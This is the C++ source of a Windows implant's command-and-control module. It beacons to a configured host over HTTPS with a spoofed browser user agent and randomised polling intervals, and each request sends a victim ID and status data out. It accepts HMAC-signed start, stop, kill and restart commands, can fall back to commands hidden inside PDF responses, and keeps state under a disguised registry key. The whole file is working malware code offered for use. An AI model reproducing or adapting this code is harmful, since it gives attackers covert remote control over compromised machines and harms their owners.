#include <windows.h>
#include <winhttp.h>
#include <bcrypt.h>
#include <string>
#include <vector>
#include "cfg.h"
#include "c2.h"
#pragma comment(lib,"winhttp.lib")
#pragma comment(lib,"bcrypt.lib")

static bool (*pStart)(int);
static void (*pStop)();
static void (*pKill)();
static std::wstring (*pStatus)();
static ULONGLONG g_seq = 0, g_last = 0;
static BYTE g_key[32];
static volatile LONG g_run = 1;

// ---------------------------------------------------------------- crypto
static void Hmac(const BYTE* k, DWORD kl, const BYTE* d, DWORD dl, BYTE out[32]) {
    BCRYPT_ALG_HANDLE a; BCRYPT_HASH_HANDLE h;
    DWORD cb = 0, ol = 0;
    memset(out, 0, 32);
    if (BCryptOpenAlgorithmProvider(&a, BCRYPT_SHA256_ALGORITHM, nullptr, BCRYPT_ALG_HANDLE_HMAC_FLAG) < 0) return;
    if (BCryptGetProperty(a, BCRYPT_OBJECT_LENGTH, (PUCHAR)&cb, sizeof(cb), &ol, 0) < 0 ||
        !cb || cb > 0x10000) { BCryptCloseAlgorithmProvider(a, 0); return; }
    std::vector<BYTE> o(cb);
    if (BCryptCreateHash(a, &h, o.data(), cb, (PUCHAR)k, kl, 0) >= 0) {
        BCryptHashData(h, (PUCHAR)d, dl, 0);
        BCryptFinishHash(h, out, 32, 0);
        BCryptDestroyHash(h);
    }
    BCryptCloseAlgorithmProvider(a, 0);
}

static void DeriveKey() {
    // static key so the PDF console and the implant agree
    { const wchar_t* h = C2_KEY_HEX; for (int i = 0; i < 32; i++) { wchar_t c = h[i * 2]; auto hv = [](wchar_t ch){ return ch>='0'&&ch<='9'?ch-'0':(ch>='a'&&ch<='f'?ch-'a'+10:0); }; g_key[i] = (BYTE)((hv(c) << 4) | hv(h[i*2+1])); } return; }
    wchar_t guid[128] = { 0 }; DWORD gz = sizeof(guid), t = REG_SZ;
    RegGetValueW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Cryptography", L"MachineGuid",
                 RRF_RT_REG_SZ, &t, guid, &gz);
    DWORD vol = 0;
    GetVolumeInformationW(L"C:\\", nullptr, 0, &vol, nullptr, nullptr, nullptr, 0);
    // MachineGuid is UTF-16. Casting it to char* and using %s truncates at the
    // first NUL, leaving one hex character of entropy. Hash the raw bytes.
    BYTE seed[520]; DWORD n = (DWORD)(wcslen(guid) * sizeof(wchar_t));
    if (n > sizeof(seed) - 4) n = sizeof(seed) - 4;
    memcpy(seed, guid, n);
    memcpy(seed + n, &vol, 4); n += 4;
    Hmac((const BYTE*)BUILD_TAG, (DWORD)strlen(BUILD_TAG), seed, n, g_key);
}

static std::string B64(const std::vector<BYTE>& in) {
    DWORD n = 0;
    CryptBinaryToStringA(in.data(), (DWORD)in.size(), CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF, nullptr, &n);
    std::string s(n, 0);
    CryptBinaryToStringA(in.data(), (DWORD)in.size(), CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF, &s[0], &n);
    s.resize(n ? n - 1 : 0);
    return s;
}
static bool UnB64(const std::string& s, std::vector<BYTE>& out) {
    DWORD n = 0;
    if (!CryptStringToBinaryA(s.c_str(), 0, CRYPT_STRING_BASE64, nullptr, &n, nullptr, nullptr)) return false;
    out.resize(n);
    return CryptStringToBinaryA(s.c_str(), 0, CRYPT_STRING_BASE64, out.data(), &n, nullptr, nullptr) != FALSE;
}

// ---------------------------------------------------------------- http
static bool HttpGet(const wchar_t* accept, std::string& body, std::wstring* etag) {
    bool ok = false;
    HINTERNET s = WinHttpOpen(L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36", WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY,
                              nullptr, nullptr, 0);
    if (!s) return false;
    WinHttpSetTimeouts(s, C2_TIMEOUT_S * 1000, C2_TIMEOUT_S * 1000, C2_TIMEOUT_S * 1000, C2_TIMEOUT_S * 1000);

    std::wstring url = std::wstring(C2_PATH) + L"?id=" + CfgVictimId() + L"&s=" + std::to_wstring(g_seq);
    if (pStatus) {
        std::wstring st = pStatus();
        std::string nb(st.begin(), st.end());
        std::vector<BYTE> raw(nb.begin(), nb.end());
        std::string eb = B64(raw); std::wstring enc(eb.begin(), eb.end());
        url += L"&st=" + enc;
    }
    HINTERNET c = WinHttpConnect(s, CFG_HOST, 443, 0);
    HINTERNET r = c ? WinHttpOpenRequest(c, L"GET", url.c_str(), nullptr, nullptr, nullptr, WINHTTP_FLAG_SECURE) : nullptr;
    if (r) {
        std::wstring hdr = std::wstring(L"Accept: ") + accept + L"\r\n";
        if (etag && !etag->empty()) hdr += L"If-None-Match: " + *etag + L"\r\n";
        WinHttpAddRequestHeaders(r, hdr.c_str(), (DWORD)-1L, WINHTTP_ADDREQ_FLAG_ADD);
        if (WinHttpSendRequest(r, nullptr, 0, nullptr, 0, 0, 0) && WinHttpReceiveResponse(r, nullptr)) {
            DWORD code = 0, cl = sizeof(code);
            WinHttpQueryHeaders(r, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                WINHTTP_HEADER_NAME_BY_INDEX, &code, &cl, WINHTTP_NO_HEADER_INDEX);
            if (code == 200) {
                DWORD g = 0; BYTE buf[2048];
                while (WinHttpReadData(r, buf, sizeof(buf), &g) && g && body.size() < 65536)
                    body.append((char*)buf, g);
                ok = !body.empty();
            } else if (code == 304) ok = false;
            if (etag && ok) {
                wchar_t ev[256]; DWORD ez = sizeof(ev);
                if (WinHttpQueryHeaders(r, WINHTTP_QUERY_ETAG, WINHTTP_HEADER_NAME_BY_INDEX,
                                        ev, &ez, WINHTTP_NO_HEADER_INDEX)) *etag = ev;
            }
        }
        WinHttpCloseHandle(r);
    }
    if (c) WinHttpCloseHandle(c);
    WinHttpCloseHandle(s);
    return ok;
}

// ---------------------------------------------------------------- pdf fallback
static bool FromPdf(const std::string& pdf, std::string& out) {
    for (size_t i = 0; i + 10 < pdf.size(); i++) {
        if (pdf.compare(i, 10, "/Contents(")) continue;
        std::string v; int depth = 1;
        for (size_t j = i + 10; j < pdf.size() && depth; j++) {
            char ch = pdf[j];
            if (ch == '\\' && j + 1 < pdf.size()) v += pdf[++j];
            else if (ch == '(') { depth++; v += ch; }
            else if (ch == ')') { if (!--depth) break; v += ch; }
            else v += ch;
        }
        if (!v.empty()) { out = v; return true; }
    }
    return false;
}

// ---------------------------------------------------------------- exec
static void SetSeq(ULONGLONG v) {
    wchar_t b[24]; wsprintfW(b, L"%llu", v);
    RegSetKeyValueW(HKEY_CURRENT_USER, L"Software\\SysCache", L"seq", REG_SZ, b, (DWORD)((wcslen(b) + 1) * 2));
}
static void GetSeq() {
    wchar_t b[24] = { 0 }; DWORD sz = sizeof(b), t = REG_SZ;
    if (RegGetValueW(HKEY_CURRENT_USER, L"Software\\SysCache", L"seq", RRF_RT_REG_SZ, &t, b, &sz) == ERROR_SUCCESS)
        g_seq = wcstoull(b, nullptr, 10);
}

static void Exec(const std::vector<BYTE>& blk) {
    if (blk.size() < 43) return;          // 8 seq + 1 cmd + 2 arg + 32 mac
    BYTE mac[32];
    Hmac(g_key, 32, blk.data(), 11, mac);
    if (memcmp(mac, blk.data() + 11, 32)) return;

    ULONGLONG seq = 0; memcpy(&seq, blk.data(), 8);
    // a server redeploy restarts at 1; treat a large backwards jump as a reset
    if (seq <= g_seq) {
        if (g_seq - seq < 4096) return;
        g_seq = 0;
    }

    char cmd = (char)blk[8];
    USHORT arg = 0; memcpy(&arg, blk.data() + 9, 2);
    switch (cmd) {
        case 'S': if (pStart) pStart(arg ? arg : 35); break;
        case 'P': if (pStop) pStop(); break;
        case 'K': if (pKill) pKill(); break;
        case 'R': if (pStop) pStop(); if (pStart) pStart(arg ? arg : 35); break;
    }
    g_seq = seq;
    SetSeq(seq);
}

void C2Poll() {
    ULONGLONG now = GetTickCount64();
    if (now - g_last < (ULONGLONG)(C2_MIN_S + (rand() % (C2_MAX_S - C2_MIN_S))) * 1000) return;
    g_last = now;

    std::string body; static std::wstring etag;
    std::vector<BYTE> blk;

    if (HttpGet(L"application/json", body, &etag)) {
        size_t p = body.find("\"b\":\"");
        if (p != std::string::npos) {
            size_t e = body.find('"', p + 5);
            if (e != std::string::npos && UnB64(body.substr(p + 5, e - p - 5), blk)) Exec(blk);
        }
        return;
    }
    body.clear();
    if (HttpGet(L"application/pdf", body, nullptr)) {
        std::string b64;
        if (FromPdf(body, b64) && UnB64(b64, blk)) Exec(blk);
    }
}

static DWORD WINAPI Poller(LPVOID) {
    Sleep(30000);
    while (g_run) { C2Poll(); Sleep(15000); }
    return 0;
}

void C2ThreadStart() { CreateThread(nullptr, 0, Poller, nullptr, 0, nullptr); }

static void (*pPoll)();
void C2Init(bool (*s)(int), void (*t)(), void (*k)(), std::wstring (*st)(), void (*poll)()) {
    pPoll = poll;
    pStart = s; pStop = t; pKill = k; pStatus = st;
    DeriveKey();
    GetSeq();
}